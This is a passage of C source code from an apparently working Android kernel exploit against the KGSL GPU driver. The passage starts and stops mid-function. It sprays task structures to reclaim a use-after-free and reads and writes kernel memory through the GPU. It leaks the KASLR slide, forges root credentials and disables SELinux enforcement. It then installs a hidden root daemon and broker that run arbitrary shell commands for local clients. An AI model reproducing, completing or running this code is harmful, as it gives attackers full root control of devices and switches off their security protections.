            memcpy(&ss_initialized_value, target + enforcing_offset + 4,
                   sizeof(ss_initialized_value));
            printf("SELINUX_ENFORCING_CANDIDATE base=0x%llx offset=0x%zx "
                   "value=%u ss_initialized=%u\n",
                   (unsigned long long)bases[base_index], enforcing_offset,
                   enforcing_value, ss_initialized_value);
            if (enforcing_value != 1) {
                printf("SELINUX_ENFORCING_VALUE_UNEXPECTED\n");
                break;
            }
            *(volatile uint32_t *)(target + enforcing_offset) = 0;
            __sync_synchronize();
            usleep(100000);
            memcpy(&enforcing_value, target + enforcing_offset, sizeof(enforcing_value));
            mode = read_enforce_mode();
            printf("SELINUX_ENFORCING_WRITE base=0x%llx value_after=%u mode=%c\n",
                   (unsigned long long)bases[base_index], enforcing_value, mode);
            if (mode == '0')
                disabled = 1;
            break;
        }
        gpu_write64(gpu, candidate->gpu_va + 8, candidate->original);
        usleep(500000);
        return disabled ? 0 : -1;
    }
    return -1;
}

static int apply_memory_pressure(size_t size) {
    unsigned char *mapping = mmap(NULL, size, PROT_READ | PROT_WRITE,
                                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (mapping == MAP_FAILED)
        return -1;
    for (size_t offset = 0; offset < size; offset += PAGE_SIZE)
        ((volatile unsigned char *)mapping)[offset] = (unsigned char)(offset >> 12);
    munmap(mapping, size);
    return 0;
}

static unsigned char *held_pressure_mapping;
static size_t held_pressure_size;

/*
 * Keep a resident mapping alive while the UAF pages are freed and while the
 * task_struct slabs are allocated. MADV_DONTFORK is essential: otherwise every
 * sprayed child would inherit the pressure VMA's page tables and multiply the
 * cost of the child spray.
 */
static int hold_memory_pressure(size_t size) {
    unsigned char *mapping = mmap(NULL, size, PROT_READ | PROT_WRITE,
                                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (mapping == MAP_FAILED)
        return -1;
    if (madvise(mapping, size, MADV_DONTFORK) != 0) {
        int saved_errno = errno;
        munmap(mapping, size);
        errno = saved_errno;
        return -1;
    }
    for (size_t offset = 0; offset < size; offset += PAGE_SIZE)
        ((volatile unsigned char *)mapping)[offset] = (unsigned char)(offset >> 12);
    held_pressure_mapping = mapping;
    held_pressure_size = size;
    return 0;
}

static void release_held_pressure(void) {
    if (held_pressure_mapping != NULL && held_pressure_size != 0) {
        size_t size = held_pressure_size;
        munmap(held_pressure_mapping, held_pressure_size);
        held_pressure_mapping = NULL;
        held_pressure_size = 0;
        printf("PREPRESSURE_RELEASED mb=%llu\n",
               (unsigned long long)(size / (1024 * 1024)));
    }
}

static int start_socket_holder(struct shared_state *shared, unsigned int count) {
    pid_t pid = fork();
    if (pid != 0)
        return pid;
    struct rlimit limit = {16384, 16384};
    setsid();
    setrlimit(RLIMIT_NOFILE, &limit);
    prctl(PR_SET_NAME, "coral_sockhold", 0, 0, 0);
    if (count > 16384)
        count = 16384;
    unsigned int created = 0;
    for (unsigned int i = 0; i < count; ++i) {
        socket_fds[i] = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
        if (socket_fds[i] < 0)
            break;
        ++created;
    }
    __atomic_store_n(&shared->eventfd_ready, (int)created, __ATOMIC_RELEASE);
    for (;;)
        pause();
}

static int spray_tasks(struct shared_state *shared, unsigned int requested) {
    unsigned int created = 0;
    for (unsigned int i = 0; i < requested; ++i) {
        pid_t pid = fork();
        if (pid < 0) {
            fprintf(stderr, "fork stopped at %u: %s\n", i, strerror(errno));
            break;
        }
        if (pid == 0) {
            char comm[16];
            snprintf(comm, sizeof(comm), "CORAL%05d", getpid());
            prctl(PR_SET_NAME, comm, 0, 0, 0);
            while (__atomic_load_n(&shared->slots[i].action, __ATOMIC_ACQUIRE) == 0)
                usleep(100000);
            if (shared->slots[i].action == 1)
                selected_child(shared, (int)i);
            _exit(0);
        }
        shared->slots[i].pid = pid;
        ++created;
    }
    return (int)created;
}

static void stop_spray(struct shared_state *shared, unsigned int count, pid_t exclude) {
    for (unsigned int i = 0; i < count; ++i) {
        pid_t pid = shared->slots[i].pid;
        if (pid <= 0 || pid == exclude)
            continue;
        __atomic_store_n(&shared->slots[i].action, 2, __ATOMIC_RELEASE);
        kill(pid, SIGTERM);
    }
    for (unsigned int i = 0; i < count; ++i) {
        pid_t pid = shared->slots[i].pid;
        if (pid > 0 && pid != exclude) {
            while (waitpid(pid, NULL, 0) < 0 && errno == EINTR)
                ;
        }
    }
}

static int prepare_root_socket(void) {
    struct sockaddr_un address = {0};
    int fd = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (fd < 0)
        return -1;
    address.sun_family = AF_UNIX;
    address.sun_path[0] = '\0';
    snprintf(address.sun_path + 1, sizeof(address.sun_path) - 1, "%s", ROOT_SOCKET);
    socklen_t length = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + strlen(ROOT_SOCKET));
    if (bind(fd, (struct sockaddr *)&address, length) != 0 || listen(fd, 8) != 0) {
        close(fd);
        return -1;
    }
    return fd;
}

static int write_client_all(int fd, const void *data, size_t length) {
    const unsigned char *buffer = data;
    size_t offset = 0;
    while (offset < length) {
        ssize_t sent = write(fd, buffer + offset, length - offset);
        if (sent > 0) {
            offset += (size_t)sent;
            continue;
        }
        if (sent < 0 && errno == EINTR)
            continue;
        return -1;
    }
    return 0;
}

static void run_shell_broker(struct shared_state *shared) {
    int listener = root_listener;
    signal(SIGPIPE, SIG_IGN);
    setsid();
    prctl(PR_SET_NAME, "coral_broker", 0, 0, 0);
    close(root_output_pipe[1]);
    for (int fd = 3; fd < 256; ++fd) {
        if (fd != listener && fd != root_output_pipe[0] && fd != root_null_fd)
            close(fd);
    }
    if (root_null_fd >= 0) {
        dup2(root_null_fd, STDIN_FILENO);
        dup2(root_null_fd, STDOUT_FILENO);
        dup2(root_null_fd, STDERR_FILENO);
    }
    fcntl(root_output_pipe[0], F_SETFL, fcntl(root_output_pipe[0], F_GETFL) | O_NONBLOCK);
    __atomic_store_n(&shared->daemon_stage, 1, __ATOMIC_RELEASE);
    for (;;) {
        size_t used = 0;
        int command_complete = 0;
        int client_dead = 0;
        int client = accept(listener, NULL, NULL);
        if (client < 0) {
            if (errno == EINTR)
                continue;
            usleep(10000);
            continue;
        }
        struct ucred peer;
        socklen_t peer_length = sizeof(peer);
        if (getsockopt(client, SOL_SOCKET, SO_PEERCRED, &peer, &peer_length) != 0 ||
            peer_length != sizeof(peer) || (peer.uid != 0 && peer.uid != 2000)) {
            close(client);
            continue;
        }
        struct timeval receive_timeout = {.tv_sec = 5, .tv_usec = 0};
        if (setsockopt(client, SOL_SOCKET, SO_RCVTIMEO,
                       &receive_timeout, sizeof(receive_timeout)) != 0) {
            close(client);
            continue;
        }
        while (used + 1 < sizeof(shared->command)) {
            ssize_t got = read(client, shared->command + used, 1);
            if (got > 0) {
                ++used;
                if (shared->command[used - 1] == '\0') {
                    command_complete = 1;
                    break;
                }
                continue;
            }
            if (got < 0 && errno == EINTR)
                continue;
            break;
        }
        if (!command_complete || used <= 1) {
            close(client);
            continue;
        }
        shared->command_done = 0;
        unsigned int seq = __atomic_add_fetch(&shared->command_seq, 1, __ATOMIC_RELEASE);
        for (;;) {
            int done = __atomic_load_n(&shared->command_done, __ATOMIC_ACQUIRE) == seq;
            char buffer[4096];
            ssize_t got = read(root_output_pipe[0], buffer, sizeof(buffer));
            if (got > 0) {
                if (!client_dead && write_client_all(client, buffer, (size_t)got) != 0)
                    client_dead = 1;
                continue;
            }
            if (got == 0)
                break;
            if (errno == EINTR)
                continue;
            if (errno == EAGAIN || errno == EWOULDBLOCK) {
                if (done)
                    break;
                usleep(1000);
                continue;
            }
            break;
        }
        unsigned char result = 1;
        if (shared->command_done == seq) {
            if (WIFEXITED(shared->child_status))
                result = (unsigned char)WEXITSTATUS(shared->child_status);
            else if (WIFSIGNALED(shared->child_status))
                result = (unsigned char)(128 + WTERMSIG(shared->child_status));
        }
        if (!client_dead)
            write_client_all(client, &result, 1);
        close(client);
    }
}

static void run_root_daemon(struct shared_state *shared) {
    setsid();
    prctl(PR_SET_NAME, "coral_rootd", 0, 0, 0);
    close(root_output_pipe[0]);
    for (int fd = 3; fd < 256; ++fd) {
        if (fd != root_output_pipe[1] && fd != root_null_fd)
            close(fd);
    }
    if (root_null_fd >= 0) {
        dup2(root_null_fd, STDIN_FILENO);
        dup2(root_null_fd, STDOUT_FILENO);
        dup2(root_null_fd, STDERR_FILENO);
    }
    unsigned int handled = 0;
    for (;;) {
        unsigned int seq = __atomic_load_n(&shared->command_seq, __ATOMIC_ACQUIRE);
        if (seq == handled) {
            usleep(1000);
            continue;
        }
        char command[4096];
        memcpy(command, shared->command, sizeof(command));
        command[sizeof(command) - 1] = '\0';
        handled = seq;
        shared->exec_stage = 0;
        shared->exec_errno = 0;
        shared->child_status = 0;
        __atomic_store_n(&shared->command_ack, seq, __ATOMIC_RELEASE);
        pid_t pid = fork();
        if (pid == 0) {
            shared->exec_stage = 1;
            setgroups(0, NULL);
            setresgid(0, 0, 0);
            setresuid(0, 0, 0);
            shared->exec_stage = 2;
            dup2(root_null_fd, STDIN_FILENO);
            dup2(root_output_pipe[1], STDOUT_FILENO);
            dup2(root_output_pipe[1], STDERR_FILENO);
            shared->exec_stage = 3;
            execl("/system/bin/sh", "sh", "-c", command, NULL);
            shared->exec_errno = errno;
            shared->exec_stage = 4;
            dprintf(root_output_pipe[1], "exec failed uid=%d errno=%d\n", getuid(), errno);
            _exit(127);
        }
        if (pid > 0) {
            int status = 0;
            while (waitpid(pid, &status, 0) < 0 && errno == EINTR)
                ;
            shared->child_status = status;
        } else {
            shared->exec_errno = errno;
        }
        __atomic_store_n(&shared->command_done, seq, __ATOMIC_RELEASE);
    }
}

static void selected_child(struct shared_state *shared, int index) {
    (void)index;
    if (pipe2(root_output_pipe, O_CLOEXEC) != 0) {
        shared->root_result = -1;
        shared->daemon_errno = errno;
        __atomic_store_n(&shared->stage, 3, __ATOMIC_RELEASE);
        return;
    }
    pid_t broker = fork();
    if (broker == 0) {
        run_shell_broker(shared);
        _exit(0);
    }
    if (broker < 0) {
        shared->root_result = -1;
        shared->daemon_errno = errno;
        __atomic_store_n(&shared->stage, 3, __ATOMIC_RELEASE);
        return;
    }
    shared->broker_pid = broker;
    shared->child_step = 1;
    __atomic_store_n(&shared->stage, 1, __ATOMIC_RELEASE);
    for (unsigned int i = 0; i < 1000; ++i) {
        if (__atomic_load_n(&shared->stage, __ATOMIC_ACQUIRE) == 2)
            break;
        usleep(10000);
    }
    shared->observed_uid = getuid();
    shared->root_result = getuid() == 0 ? 0 : -1;
    if (shared->root_result != 0)
        snprintf(shared->error, sizeof(shared->error), "init_cred did not produce uid zero");
    record_self_selinux_context(shared);
    if (shared->selinux_mode == SELINUX_MODE_FS ||
        shared->selinux_mode == SELINUX_MODE_AUTO) {
        shared->selinux_fs_attempted = 1;
        shared->selinux_fs_errno = 0;
        int sfd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
        if (sfd < 0) {
            shared->selinux_fs_errno = errno;
        } else {
            ssize_t written = write(sfd, "0", 1);
            if (written != 1)
                shared->selinux_fs_errno = errno;
            close(sfd);
        }
        char mode = read_enforce_mode();
        shared->selinux_enforce_after = (mode == '0');
        if (mode == '0')
            shared->selinux_fs_success = 1;
    }
    __atomic_store_n(&shared->stage, 3, __ATOMIC_RELEASE);
    for (unsigned int i = 0; i < 1000; ++i) {
        if (__atomic_load_n(&shared->stage, __ATOMIC_ACQUIRE) == 4)
            break;
        usleep(10000);
    }
    if (shared->root_result == 0 && shared->stage == 4)
        run_root_daemon(shared);
}

static int client_connect(void) {
    struct sockaddr_un address = {0};
    int fd = -1;
    address.sun_family = AF_UNIX;
    address.sun_path[0] = '\0';
    snprintf(address.sun_path + 1, sizeof(address.sun_path) - 1, "%s", ROOT_SOCKET);
    socklen_t length = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + strlen(ROOT_SOCKET));
    for (unsigned int i = 0; i < 100; ++i) {
        fd = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
        if (fd < 0)
            return -1;
        if (connect(fd, (struct sockaddr *)&address, length) == 0)
            return fd;
        close(fd);
        usleep(100000);
    }
    return -1;
}

static int hex_nibble(char c) {
    if (c >= '0' && c <= '9')
        return c - '0';
    if (c >= 'a' && c <= 'f')
        return c - 'a' + 10;
    if (c >= 'A' && c <= 'F')
        return c - 'A' + 10;
    return -1;
}

static int run_client(int argc, char **argv) {
    char command[4096] = {0};
    size_t used = 0;
    int start = 1;
    int fd;
    if (argc == 1) {
        snprintf(command, sizeof(command), "id");
    } else if (argc == 3 && strcmp(argv[1], "--hex") == 0) {
        size_t length = strlen(argv[2]);
        if (length == 0 || (length & 1) != 0 || length / 2 >= sizeof(command))
            return 2;
        for (size_t i = 0; i < length / 2; ++i) {
            int high = hex_nibble(argv[2][i * 2]);
            int low = hex_nibble(argv[2][i * 2 + 1]);
            if (high < 0 || low < 0)
                return 2;
            command[i] = (char)((high << 4) | low);
        }
        command[length / 2] = '\0';
    } else {
        if (argc > 2 && strcmp(argv[1], "-c") == 0)
            start = 2;
        for (int i = start; i < argc; ++i) {
            int written = snprintf(command + used, sizeof(command) - used, "%s%s",
                                   used == 0 ? "" : " ", argv[i]);
            if (written < 0 || (size_t)written >= sizeof(command) - used)
                return 1;
            used += (size_t)written;
        }
    }
    fd = client_connect();
    if (fd < 0) {
        fprintf(stderr, "kgsl root daemon unavailable: %s\n", strerror(errno));
        return 1;
    }
    signal(SIGPIPE, SIG_IGN);
    if (write(fd, command, strlen(command) + 1) != (ssize_t)(strlen(command) + 1)) {
        close(fd);
        return 1;
    }
    unsigned char buffer[4096];
    unsigned char pending = 1;
    int have_pending = 0;
    ssize_t got;
    shutdown(fd, SHUT_WR);
    while ((got = read(fd, buffer, sizeof(buffer))) > 0) {
        if (have_pending && write(STDOUT_FILENO, &pending, 1) != 1) {
            close(fd);
            return 1;
        }
        ssize_t offset = 0;
        while (offset < got - 1) {
            ssize_t sent = write(STDOUT_FILENO, buffer + offset, (size_t)(got - 1 - offset));
            if (sent <= 0) {
                close(fd);
                return 1;
            }
            offset += sent;
        }
        pending = buffer[got - 1];
        have_pending = 1;
    }
    close(fd);
    return got < 0 || !have_pending ? 1 : pending;
}

static int find_slot(struct shared_state *shared, unsigned int count, pid_t pid) {
    for (unsigned int i = 0; i < count; ++i) {
        if (shared->slots[i].pid == pid)
            return (int)i;
    }
    return -1;
}

/*
 * The static init_task does not carry a sched_class pointer, and this vendor
 * task_struct layout differs from the Pixel 4 XL.  Locate the child's
 * sched_class pointer by scanning its first page for a pointer congruent to
 * fair_sched_class modulo the 2 MiB KASLR alignment.
 */
static int pointer_to_slide(uint64_t value, uint64_t link_address,
                            uint64_t *slide_out)
{
    const uint64_t low_mask = (1ULL << 21) - 1;
    uint64_t slide;
    if ((value >> 48) != 0xffff)
        return -1;
    if ((value & low_mask) != (link_address & low_mask))
        return -1;
    if (value < link_address)
        return -1;
    slide = value - link_address;
    if ((slide & low_mask) != 0)
        return -1;
    if (slide > 0x8000000000ULL)
        return -1;
    *slide_out = slide;
    return 0;
}

static int find_exact_pointer_in_page(const unsigned char *page, uint64_t target)
{
    for (size_t offset = 0; offset + sizeof(uint64_t) <= PAGE_SIZE; offset += 8) {
        uint64_t value;
        memcpy(&value, page + offset, sizeof(value));
        if (value == target)
            return (int)offset;
    }
    return -1;
}

static int find_fair_sched_slide(const unsigned char *page, uint64_t *slide_out)
{
    for (size_t offset = 0; offset + sizeof(uint64_t) <= PAGE_SIZE; offset += 8) {
        uint64_t value;
        uint64_t slide;
        memcpy(&value, page + offset, sizeof(value));
        if (pointer_to_slide(value, FAIR_SCHED_CLASS_NOKASLR, &slide) != 0)
            continue;
        *slide_out = slide;
        printf("FAIR_SCHED_CLASS_POINTER offset=0x%zx value=0x%llx\n",
               offset, (unsigned long long)value);
        return 0;
    }
    return -1;
}

static int run_exploit(int fd, struct resources *res, unsigned int delay_us,
                       struct shared_state *shared) {
    struct gpu_state gpu;
    unsigned char *page = NULL;
    uint64_t found_va = 0;
    uint64_t storage_gpu_va = 0;
    uint64_t storage_kernel_base = 0;
    uint32_t shell_sid = 0;
    unsigned int task_candidates = 0;
    unsigned int comm_hits = 0;
    unsigned int other_comm_hits = 0;
    unsigned int any_other_comm_hits = 0;
    unsigned int unexpected_comm_hits = 0;
    unsigned int kgsl_comm_hits = 0;
    unsigned int addr_hits = 0;
    unsigned int slot_fail = 0;
    unsigned int kill_fail = 0;
    unsigned int kaslr_fail = 0;
    unsigned int cred_fail = 0;
    unsigned int task_samples = 0;
    uint64_t value = 0;
    pid_t selected_pid = 0;
    unsigned int created = 0;
    int rc = 1;
    (void)res;
    (void)delay_us;
    memset(shared, 0, sizeof(*shared));
    shared->selected_index = -1;
    shared->selinux_mode = g_selinux_mode;
    printf("selinux_mode=%s\n", selinux_mode_name(shared->selinux_mode));
    unsigned int pressure_mb = 768;
    unsigned int spray_count = SPRAY_INITIAL;
    const char *pressure_env = getenv("KGSL_PRESSURE_MB");
    const char *tasks_env = getenv("KGSL_TASKS");
    if (pressure_env != NULL && pressure_env[0] != '\0')
        pressure_mb = (unsigned int)strtoul(pressure_env, NULL, 0);
    if (tasks_env != NULL && tasks_env[0] != '\0') {
        unsigned long requested = strtoul(tasks_env, NULL, 0);
        if (requested > SPRAY_MAX)
            requested = SPRAY_MAX;
        if (requested >= 100)
            spray_count = (unsigned int)requested;
    }
    printf("MEMORY_PRESSURE_START mb=%u\n", pressure_mb);
    if (pressure_mb != 0 && apply_memory_pressure((size_t)pressure_mb * 1024U * 1024U) != 0)
        fprintf(stderr, "memory pressure failed: %s\n", strerror(errno));
    printf("MEMORY_PRESSURE_DONE\n");
    printf("UAF_FREED spraying_tasks=%u\n", spray_count);
    created = (unsigned int)spray_tasks(shared, spray_count);
    printf("tasks_created=%u\n", created);
    if (created < 100)
        goto out;
    if (gpu_setup(&gpu, fd) != 0) {
        fprintf(stderr, "GPU setup failed: %s\n", strerror(errno));
        goto out;
    }
    if (gpu_write64(&gpu, gpu.dst_gpu, 0x1122334455667788ULL) != 0) {
        fprintf(stderr, "GPU write self-test submission failed\n");
        goto out_gpu;
    }
    msync(gpu.dst_mapping, PAGE_SIZE, MS_SYNC | MS_INVALIDATE);
    memcpy(&value, gpu.dst_mapping, sizeof(value));
    if (value != 0x1122334455667788ULL) {
        fprintf(stderr, "GPU write self-test mismatch: 0x%llx\n", (unsigned long long)value);
        goto out_gpu;
    }
    printf("GPU_WRITE_SELFTEST_PASS\n");
    printf("MMAP_SPRAY_START\n");
    if (create_mmap_spray() != 0)
        fprintf(stderr, "mmap spray stopped early at %u\n", mmap_spray_done);
    printf("MMAP_SPRAY_DONE count=%u\n", mmap_spray_done);
    release_held_pressure();
    page = malloc(PAGE_SIZE);
    if (page == NULL)
        goto out_gpu;
    printf("SCAN_START pages=%llu\n", (unsigned long long)(UAF_SIZE / PAGE_SIZE));
    pt_candidate_count = 0;
    unsigned int nonzero_pages = 0;
    for (unsigned int storage_round = 0; storage_round < 1 && storage_gpu_va == 0; ++storage_round) {
        if (storage_round != 0) {
            shared->eventfd_ready = 0;
            if (start_socket_holder(shared, 16384) < 0)
                goto out_gpu;
            for (unsigned int i = 0; i < 1000; ++i) {
                if (__atomic_load_n(&shared->eventfd_ready, __ATOMIC_ACQUIRE) != 0)
                    break;
                usleep(10000);
            }
            printf("SOCKET_HOLDER round=%u ready=%d\n", storage_round, shared->eventfd_ready);
        }
        nonzero_pages = 0;
    for (uint64_t va = UAF_START; va < UAF_START + UAF_SIZE; va += PAGE_SIZE) {
        uint64_t address_limit;
        unsigned int nonzero_dwords = 0;
        unsigned int page_index = (unsigned int)((va - UAF_START) / PAGE_SIZE);
        if (gpu_read_page(&gpu, va, page) != 0) {
            fprintf(stderr, "GPU page read failed at 0x%llx: %s\n",
                    (unsigned long long)va, strerror(errno));
            goto out_gpu;
        }
        memcpy(&address_limit, page + ADDR_LIMIT_OFFSET, sizeof(address_limit));
        for (unsigned int i = 0; i < 1024; ++i) {
            if (((uint32_t *)page)[i] != 0)
                ++nonzero_dwords;
        }
        if (nonzero_dwords != 0)
            ++nonzero_pages;
        if (pt_candidate_count < MAX_PT_CANDIDATES && nonzero_dwords == 10) {
            uint32_t *data = (uint32_t *)page;
            if (data[2] && data[3] && data[6] && data[7] && data[10] &&
                data[11] && data[14] && data[15] && data[18] && data[19] &&
                (data[2] & 3) == 3 && (data[6] & 3) == 3) {
                uint64_t *pte = (uint64_t *)page;
                pt_candidates[pt_candidate_count].gpu_va = va;
                pt_candidates[pt_candidate_count].original = pte[1];
                pt_candidates[pt_candidate_count].alias = pte[3];
                if (pt_candidate_count < 3)
                    printf("PT_CANDIDATE=%u gpu_va=0x%llx flags=0x%x,0x%x\n", pt_candidate_count,
                           (unsigned long long)va, data[2] & 0xfff, data[6] & 0xfff);
                ++pt_candidate_count;
            }
        }
        if (page_index % 1000 == 0)
            printf("scan_page=%u nonzero_pages=%u\n", page_index, nonzero_pages);
        if (storage_gpu_va == 0) {
            for (unsigned int off = 0; off + 0xa0 <= PAGE_SIZE; off += 8) {
                uint64_t prot;
                uint64_t next;
                uint64_t prev;
                uint64_t object;
                uint64_t socket_slide;
                memcpy(&prot, page + off + 0x28, sizeof(prot));
                if (prot < UDP_PROT_NOKASLR ||
                    (prot & 0x1fffffULL) != (UDP_PROT_NOKASLR & 0x1fffffULL))
                    continue;
                socket_slide = prot - UDP_PROT_NOKASLR;
                if ((socket_slide & 0x1fffffULL) != 0)
                    continue;
                memcpy(&next, page + off + 0x98, sizeof(next));
                memcpy(&prev, page + off + 0xa0, sizeof(prev));
                object = next - 0x98;
                if (next == prev && (object >> 48) == 0xffff &&
                    (object & 0xfffULL) == off) {
                    storage_kernel_base = object - off;
                    storage_gpu_va = va;
                    printf("UDP_STORAGE gpu_va=0x%llx kernel_page=0x%llx object=0x%llx off=0x%x\n",
                           (unsigned long long)va, (unsigned long long)storage_kernel_base,
                           (unsigned long long)object, off);
                    break;
                }
            }
        }
        if (found_va != 0 && pt_candidate_count > 0)
            break;
        if (found_va != 0)
            continue;
        if (address_limit == USER_DS)
            ++addr_hits;
        if (memcmp(page + COMM_OFFSET, "CORAL", 5) != 0) {
            int any_other = 0;
            int known_other = 0;
            int unexpected_other = 0;
            for (size_t other_offset = 0;
                 other_offset + 5 <= PAGE_SIZE;
                 other_offset += 8) {
                uint64_t delta;
                if (memcmp(page + other_offset, "CORAL", 5) != 0)
                    continue;
                any_other = 1;
                delta = (other_offset < COMM_OFFSET) ? (COMM_OFFSET - other_offset) : ~0ULL;
                if (delta != 0 && (delta % 0x100ULL) == 0 && delta <= 7ULL * 0x100ULL)
                    known_other = 1;
                else
                    unexpected_other = 1;
                break;
            }
            if (any_other)
                ++any_other_comm_hits;
            if (known_other)
                ++other_comm_hits;
            if (unexpected_other)
                ++unexpected_comm_hits;
            for (size_t other_offset = 0;
                 other_offset + 9 <= PAGE_SIZE;
                 other_offset += 8) {
                if (memcmp(page + other_offset, "kgsl_root", 9) == 0) {
                    ++kgsl_comm_hits;
                    break;
                }
            }
            continue;
        }
        ++comm_hits;
        char comm[16] = {0};
        memcpy(comm, page + COMM_OFFSET, sizeof(comm));
        pid_t pid = (pid_t)atoi(comm + 5);
        int slot = find_slot(shared, created, pid);
        int kill_rc = slot < 0 ? -1 : kill(pid, 0);
        int kill_err = errno;
        int is_sample = task_samples < 3;
        if (is_sample) {
            printf("TASK_SAMPLE pid=%d slot=%d kill_rc=%d kill_errno=%d "
                   "addr_limit=0x%llx comm=%.16s\n",
                   pid, slot, kill_rc, kill_err, (unsigned long long)address_limit, comm);
            if (task_samples == 0) {
                for (size_t probe_offset = 0; probe_offset < 0x200; probe_offset += 8) {
                    uint64_t sample_value;
                    memcpy(&sample_value, page + probe_offset, sizeof(sample_value));
                    if ((sample_value >> 48) == 0xffff)
                        printf("SAMPLE_PTR off=0x%zx value=0x%llx\n",
                               probe_offset, (unsigned long long)sample_value);
                }
            }
            ++task_samples;
        }
        if (slot < 0) {
            ++slot_fail;
            continue;
        }
        if (kill_rc != 0) {
            ++kill_fail;
            continue;
        }
        uint64_t real_cred;
        uint64_t cred;
        uint64_t task_group;
        uint64_t group_slide = 0;
        uint64_t fair_slide = 0;
        uint64_t slide;
        int have_fair_slide = find_fair_sched_slide(page, &fair_slide) == 0;
        int have_group_slide = 0;
        uint64_t group_raw_slide = 0;
        int group_exact_fair = 0;
        memcpy(&task_group, page + SCHED_TASK_GROUP_OFFSET, sizeof(task_group));
        if ((task_group >> 48) == 0xffff) {
            group_raw_slide = task_group - ROOT_TASK_GROUP_NOKASLR;
            if (group_raw_slide <= 0x8000000000ULL &&
                (group_raw_slide & 0xfffULL) == 0) {
                group_exact_fair = find_exact_pointer_in_page(page,
                    FAIR_SCHED_CLASS_NOKASLR + group_raw_slide) >= 0;
                if (group_exact_fair) {
                    have_group_slide = 1;
                    group_slide = group_raw_slide;
                }
            }
        }
        memcpy(&real_cred, page + REAL_CRED_OFFSET, sizeof(real_cred));
        memcpy(&cred, page + SUBJECTIVE_CRED_OFFSET, sizeof(cred));
        if (is_sample) {
            printf("TASK_CANDIDATE pid=%d addr_limit=0x%llx real_cred=0x%llx "
                   "cred=0x%llx task_group=0x%llx group_raw_slide=0x%llx "
                   "group_exact_fair=%d fair_slide=0x%llx group_slide=0x%llx\n",
                   pid, (unsigned long long)address_limit,
                   (unsigned long long)real_cred, (unsigned long long)cred,
                   (unsigned long long)task_group,
                   (unsigned long long)group_raw_slide, group_exact_fair,
                   (unsigned long long)fair_slide,
                   (unsigned long long)group_slide);
        }
        if (have_fair_slide && have_group_slide && fair_slide != group_slide) {
            ++kaslr_fail;
            continue;
        }
        if (have_group_slide)
            slide = group_slide;
        else if (have_fair_slide)
            slide = fair_slide;
        else {
            ++kaslr_fail;
            continue;
        }
        if ((real_cred >> 48) != 0xffff || (cred >> 48) != 0xffff ||
            (slide & 0xfffULL) != 0) {
            ++cred_fail;
            continue;
        }
        printf("KASLR_LEAK fair=%d task_group=%d slide=0x%llx\n",
               have_fair_slide, have_group_slide,
               (unsigned long long)slide);
        found_va = va;
        selected_pid = pid;
        shared->selected_index = slot;
        shared->task_list = 0;
        shared->cred = cred;
        shared->own_task = 0;
        shared->kaslr_slide = slide;
        memcpy(shared->selected_comm, comm, sizeof(comm));
        ++task_candidates;
        if (task_candidates <= 3)
            printf("TASK_FOUND pid=%d gpu_va=0x%llx real_cred=0x%llx cred=0x%llx slide=0x%llx comm=%s\n",
                   pid, (unsigned long long)va,
                   (unsigned long long)real_cred, (unsigned long long)cred,
                   (unsigned long long)slide, comm);
        if (pt_candidate_count > 0)
            break;
    }
    }
    if (found_va == 0 || pt_candidate_count == 0) {
        fprintf(stderr, "Reclaim incomplete: task=0x%llx pt_candidates=%u nonzero_pages=%u "
                "comm_hits=%u other_comm_hits=%u any_other_comm_hits=%u "
                "unexpected_comm_hits=%u kgsl_comm_hits=%u addr_hits=%u "
                "slot_fail=%u kill_fail=%u kaslr_fail=%u cred_fail=%u\n",
                (unsigned long long)found_va, pt_candidate_count, nonzero_pages,
                comm_hits, other_comm_hits, any_other_comm_hits,
                unexpected_comm_hits, kgsl_comm_hits, addr_hits,
                slot_fail, kill_fail, kaslr_fail, cred_fail);
        goto out_gpu;
    }
    stop_spray(shared, created, selected_pid);
    created = 0;
    printf("SPRAY_CLEANUP_EARLY\n");
    __atomic_store_n(&shared->slots[shared->selected_index].action, 1, __ATOMIC_RELEASE);
    for (unsigned int i = 0; i < 3000; ++i) {
        if (__atomic_load_n(&shared->stage, __ATOMIC_ACQUIRE) != 0)
            break;
        usleep(10000);
    }
    if (shared->stage != 1) {
        fprintf(stderr, "Broker setup failed or timed out\n");
        goto out_gpu;
    }
    goto use_init_cred;
    {
        uint64_t fake_cred[21] = {0};
        uint64_t fake_tsec[3] = {0};
        uint64_t caps = 0x000000ffffffffffULL;
        uint64_t cred_address = storage_kernel_base + 0x100;
        uint64_t tsec_address = storage_kernel_base + 0x1a0;
        uint64_t real_cred_check = 0;
        uint64_t cred_check = 0;
        fake_cred[0] = 0x100000;
        fake_cred[0x30 / 8] = caps;
        fake_cred[0x38 / 8] = caps;
        fake_cred[0x40 / 8] = caps;
        fake_cred[0x78 / 8] = tsec_address;
        fake_cred[0x80 / 8] = ROOT_USER_NOKASLR + shared->kaslr_slide;
        fake_cred[0x88 / 8] = INIT_USER_NS_NOKASLR + shared->kaslr_slide;
        fake_cred[0x90 / 8] = INIT_GROUPS_NOKASLR + shared->kaslr_slide;
        fake_tsec[0] = shell_sid | ((uint64_t)shell_sid << 32);
        printf("FAKE_CRED_WRITE task=0x%llx cred=0x%llx tsec=0x%llx sid=%u\n",
               (unsigned long long)shared->own_task, (unsigned long long)cred_address,
               (unsigned long long)tsec_address, shell_sid);
        for (unsigned int i = 0; i < 21; ++i) {
            if (gpu_write64(&gpu, storage_gpu_va + 0x100 + i * 8, fake_cred[i]) != 0)
                goto out_gpu;
        }
        for (unsigned int i = 0; i < 3; ++i) {
            if (gpu_write64(&gpu, storage_gpu_va + 0x1a0 + i * 8, fake_tsec[i]) != 0)
                goto out_gpu;
        }
        uint64_t usage_check = 0;
        uint64_t security_check = 0;
        uint64_t sid_check = 0;
        if (gpu_read64(&gpu, storage_gpu_va + 0x100, &usage_check) != 0 ||
            gpu_read64(&gpu, storage_gpu_va + 0x100 + 0x78, &security_check) != 0 ||
            gpu_read64(&gpu, storage_gpu_va + 0x1a0, &sid_check) != 0 ||
            usage_check != 0x100000 || security_check != tsec_address ||
            sid_check != fake_tsec[0]) {
            fprintf(stderr, "fake credential content verification failed\n");
            goto out_gpu;
        }
